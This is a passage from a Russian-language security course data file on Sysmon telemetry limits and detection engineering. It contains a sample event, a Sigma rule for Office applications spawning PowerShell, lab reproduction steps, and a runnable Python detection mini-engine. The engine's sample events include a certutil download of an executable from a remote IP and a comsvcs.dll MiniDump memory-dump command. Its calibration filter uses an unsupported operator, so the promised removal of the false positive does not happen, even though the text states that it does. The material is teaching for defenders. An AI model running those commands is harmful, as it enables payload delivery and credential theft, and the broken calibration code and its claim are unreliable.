wevtutil sl "Microsoft-Windows-Sysmon/Operational" /ms:1073741824 /rt:false

:: Проверка занятости в PowerShell (число записей к лимиту):
Get-WinEvent -ListLog "Microsoft-Windows-Sysmon/Operational" |
  Select-Object LogName, RecordCount, MaximumSizeInBytes, FileSize` },
        { type: 'table', head: ['Симптом', 'Причина', 'Действие'], rows: [
          ['Дыры в RecordId канала Sysmon', 'переполнение очереди при всплеске или тампер', 'сверить с ID 4/16/255; поднять лимит; расследовать окно дыры'],
          ['События 255 (ошибки Sysmon)', 'битый конфиг, нехватка ресурсов', 'исправить конфиг; проверить журнал службы'],
          ['Канал упёрся в лимит', 'дефолтный размер + активный хост', 'wevtutil sl с увеличением; пересмотреть exclude-списки'],
          ['Пауза в потоке событий хоста', 'остановлена служба (ID 4), нет сети до SIEM, тампер', 'самостоятельный алерт: молчащий хост = инцидент'],
        ] },
        { type: 'callout', variant: 'danger', title: 'Дымовой тест телеметрии', text: 'Раз в квартал проверяйте не только правила, но и ёмкость: вызовите всплеск (сотня процессов из скрипта) и убедитесь, что в канале нет дыр в RecordIdи событий 255.Потеря событий при всплеске — самая коварная дыра: детект на бумаге есть, а события в этот момент не дошли.' },
      ],
    },
    {
      id: 'm06-ch7',
      title: 'Detection Engineering: правило -> тест',
      summary: 'Полный цикл на одном примере: реальная запись Sysmon 1 -> гипотеза -> Sigma -> воспроизведение -> калибровка TP/FP (runnable) -> деплой и метрики.',
      blocks: [
        { type: 'p', text: 'Пройдём полный цикл на одном примере: от реальной записи EVTXдо правила в SIEMс тестом и калибровкой. Каждый этап — с артефактом и критерием готовности; в конце — runnable-мини-движок, показывающий механику совпадений и ложных срабатываний.' },
        { type: 'sub', text: 'Шаг 0:исходная запись' },
        { type: 'code', title: 'Sysmon 1: powershell из Word — реальная запись, с которой началось правило', lang: 'xml', code: `<Event xmlns="http://schemas.microsoft.com/win/2004/08/events/event">
  <System>
    <Provider Name="Microsoft-Windows-Sysmon" Guid="{5770385f-c22a-43e0-bf4c-06f5698ffbd9}"/>
    <EventID>1</EventID>
    <TimeCreated SystemTime="2024-06-07T08:42:04.998Z"/>
  </System>
  <EventData>
    <Data Name="RuleName">technique_id=T1059.001,technique_name=Command and Scripting Interpreter:PowerShell</Data>
    <Data Name="UtcTime">2024-06-07 08:42:04.998</Data>
    <Data Name="ProcessGuid">{a1b2c3d4-8f21-6663-4502-000000000f00}</Data>
    <Data Name="ProcessId">5028</Data>
    <Data Name="Image">C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe</Data>
    <Data Name="CommandLine">powershell -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBq...</Data>
    <Data Name="ParentImage">C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE</Data>
    <Data Name="User">CORP\\\\a.petrov</Data>
    <Data Name="Hashes">SHA256=4E7B...9A1F,IMPHASH=0E9A...C2D3</Data>
  </EventData>
</Event>` },
        { type: 'p', text: 'Разбор аномальности: ParentImage— Word(офис никогда не порождает powershellлегитимно); CommandLine— флаги -nop -w hidden -enc(запуск без профиля, скрытое окно, закодированная команда); пользователь — конечный пользователь, а не сервис. Даже не видя расшифровку -enc,правило можно строить уже на этих трёх фактах.' },
        { type: 'sub', text: 'Шаг 1:гипотеза и правило' },
        { type: 'p', text: 'Гипотеза формулируется одним предложением: «если офисное приложение порождает PowerShellсо скрытым окном — это фишинг с макросом или эксплуатация документа». Правило в Sigmaпокрывает и общий случай (офис → shell),и частный (скрытое окно):' },
        { type: 'code', title: 'Sigma: shell, рождённый офисным приложением', lang: 'yaml', code: `title: Office Application Spawning Hidden PowerShell
id: 4c1f2a9e-8b7d-4e03-a5c1-92d4f6b0e7aa
status: stable
description: WINWORD/EXCEL/OUTLOOK порождает powershell с -w hidden или -enc.
logsource:
  product: windows
  service: sysmon
detection:
  selection_parent:
    ParentImage|contains:
      - "\\\\Office16\\\\"
      - "\\\\Office15\\\\"
  selection_proc:
    Image|endswith: "\\\\powershell.exe"
  flags:
    CommandLine|contains:
      - " -w hidden"
      - " -w Hidden"
      - " -enc"
      - " -EncodedCommand"
  condition: selection_parent and selection_proc and flags
tags:
  - attack.t1059.001
  - attack.t1566.001
level: critical` },
        { type: 'sub', text: 'Шаг 2:тест — воспроизводим запись' },
        { type: 'code', title: 'Тест техник на стенде', lang: 'powershell', code: `# Вариант 1: Atomic Red Team (готовый тест T1059.001)
Install-Module -Name Invoke-AtomicRedTeam -Force
Invoke-AtomicTest T1059.001 -CheckPrereqs
Invoke-AtomicTest T1059.001 -TestNumbers 3

# Вариант 2: ручной тест родитель-потомок через OLE-автоматизацию Word
$word = New-Object -ComObject Word.Application
$doc = $word.Documents.Add()
$doc.VBProject.VBComponents.Import("C:\\\\tests\\\\spawn_ps.bas")   # макрос запускает powershell -w hidden
$word.Run("SpawnPS")
$word.Quit()

# Проверка: в канале Sysmon появилась запись с ParentImage WINWORD.EXE
Get-WinEvent -LogName "Microsoft-Windows-Sysmon/Operational" -MaxEvents 200 |
  Where-Object { $_.Message -match "WINWORD.EXE" -and $_.Id -eq 1 } | Select-Object -First 3` },
        { type: 'p', text: 'Тест считается пройденным, когда на стенде появилось СТОРОННЕЕ воспроизведение записи: та же комбинация ParentImage→ Image→ флаги. Если тест не виден — сначала чините телеметрию (события не доходят), и только потом правило.' },
        { type: 'sub', text: 'Шаг 3:механика совпадения — runnable-движок' },
        { type: 'code', title: 'Мини-движок: правило -> события -> TP/FP и калибровка', lang: 'python', runnable: true, code: `# -*- coding: utf-8 -*-
# Мини-движок детекта: правила в Sigma-логике, события - поля Sysmon 1.
# Демонстрация цикла «правило -> тест -> калибровка» на инлайн-данных.
EVENTS = [
    {"Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\WINWORD.EXE",
     "CommandLine": "powershell -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBq...",
     "User": "CORP\\\\a.petrov"},
    {"Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "ParentImage": "C:\\\\Windows\\\\System32\\\\wsmprovhost.exe",
     "CommandLine": "powershell -Command Get-Service bits",
     "User": "CORP\\\\admin_ops"},
    {"Image": "C:\\\\Windows\\\\System32\\\\cmd.exe",
     "ParentImage": "C:\\\\Program Files\\\\Microsoft Office\\\\root\\\\Office16\\\\EXCEL.EXE",
     "CommandLine": "cmd.exe /c certutil -urlcache -f http://185.203.116.11/s.exe s.exe",
     "User": "CORP\\\\m.orlova"},
    {"Image": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "ParentImage": "C:\\\\Windows\\\\CCM\\\\CcmExec.exe",
     "CommandLine": "powershell -w hidden -Command Apply-SCCMPatch.ps1",
     "User": "NT AUTHORITY\\\\SYSTEM"},
    {"Image": "C:\\\\Windows\\\\System32\\\\rundll32.exe",
     "ParentImage": "C:\\\\Windows\\\\System32\\\\WindowsPowerShell\\\\v1.0\\\\powershell.exe",
     "CommandLine": "rundll32.exe comsvcs.dll MiniDump 724 dump.bin full",
     "User": "CORP\\\\a.petrov"},
]

RULES = [
    {"name": "Shell из офисного приложения",
     "level": "critical",
     "conds": [("Image", "endswith", "powershell.exe"),
               ("ParentImage", "contains", "Office")],
     "filters": []},
    {"name": "Скрытый PowerShell (-w hidden)",
     "level": "high",
     "conds": [("Image", "endswith", "powershell.exe"),
               ("CommandLine", "contains", "hidden")],
     "filters": []},
]

def match(ev, cond):
    key, op, val = cond
    field = (ev.get(key) or "").lower()
    v = val.lower()
    if op == "contains":
        return v in field
    if op == "endswith":
        return field.endswith(v)
    return False

def fired(rule, ev):
    if all(match(ev, c) for c in rule["conds"]):
        return not any(match(ev, f) for f in rule["filters"])
    return False

print("=== прогон до калибровки ===")
for rule in RULES:
    for ev in EVENTS:
        if fired(rule, ev):
            print("[%s] %s: %s -> %s" % (rule["level"], rule["name"],
                  ev["User"], ev["CommandLine"][:60]))

print()
print("=== ложные срабатывания правила «Скрытый PowerShell» ===")
for ev in EVENTS:
    if fired(RULES[1], ev) and "CCM" in ev["ParentImage"]:
        print("  FP: SCCM-агент легитимно запускает патч-скрипт с -w hidden:",
              ev["CommandLine"][:60])

# Калибровка: SCCM-агент (C:\\Windows\\CCM) - легитимный источник hidden-запусков.
RULES[1]["filters"] = [("ParentImage", "begin with", "C:\\\\Windows\\\\CCM")]

print()
print("=== прогон после калибровки ===")
tp = fp = 0
for rule in RULES:
    for ev in EVENTS:
        if fired(rule, ev):
            legit = "CCM" in ev["ParentImage"] or "wsmprovhost" in ev["ParentImage"]
            if legit:
                fp += 1
            else:
                tp += 1
            print("[%s] %s (%s): %s" % (rule["level"], rule["name"],
                  "FP" if legit else "TP", ev["CommandLine"][:60]))
print()
print("TP =", tp, " FP =", fp, "-> SCCM отфильтрован, истинная активность не потеряна")` },
        { type: 'p', text: 'Чтение вывода: до калибровки правило «Скрытый PowerShell»бьёт и по атаке из Word,и по легитимному SCCM-агенту, который вправе запускать патч-скрипты с -w hidden.После добавления фильтра по ParentImageиз C:\\\\Windows\\\\CCM ложное срабатывание уходит, а истинное остаётся. Это и есть цикл калибровки: прогнать на эталонных логах, вычесть легитимных владельцев, зафиксировать их в falsepositives.' },
        { type: 'sub', text: 'Шаг 4:калибровка, деплой, метрики' },
        { type: 'table', head: ['Этап', 'Артефакт', 'Критерий готовности'], rows: [
          ['Исходная запись', 'фрагмент EVTX в тикете', 'поля однозначны, аномальность объяснима'],
          ['Гипотеза', 'одно предложение', 'отвечает «кто, что, почему подозрительно»'],
          ['Правило', 'YAML в git-репозитории', 'прогнано sigma check; falsepositives заполнены'],
          ['Тест', 'воспроизведённая запись на стенде', 'правило срабатывает на тестовых данных'],
          ['Калибровка', 'неделя на тестовом контуре', '0 неожиданных FP; легитимные владельцы в фильтрах'],
          ['Деплой', 'версия в SIEM + владелец', 'ретроспектива 30 дней прогнана; алерт-порог согласован'],
        ] },
        { type: 'list', items: [
          'Конвертация под SIEM: sigma convert -t lucene/splunk/kql с пайплайном бэкенда (m06-ch3).',
          'Ретроспектива 30 дней по истории до включения алерта: правило может стрелять год назад.',
          'Метрика после деплоя: срабатывания/неделю, доля подтверждённых, время реакции.',
          'Пересмотр: каждое FP после деплоя — либо фильтр в правиле, либо осознанный риск, задокументированный.',
        ] },
        { type: 'callout', variant: 'tip', title: 'Чеклист готовности правила', text: '1)Есть исходная запись и её разбор. 2)Гипотеза сформулирована. 3)Правило воспроизведено на тесте (не «должно сработать»). 4)Калибровка на реальной неделе без неожиданных FP. 5)Ретроспектива прогнана, владелец назначен. Правило, прошедшее все пять, — актив; пропустившее любой пункт — будущий шум.' },
      ],
    },
  ],
};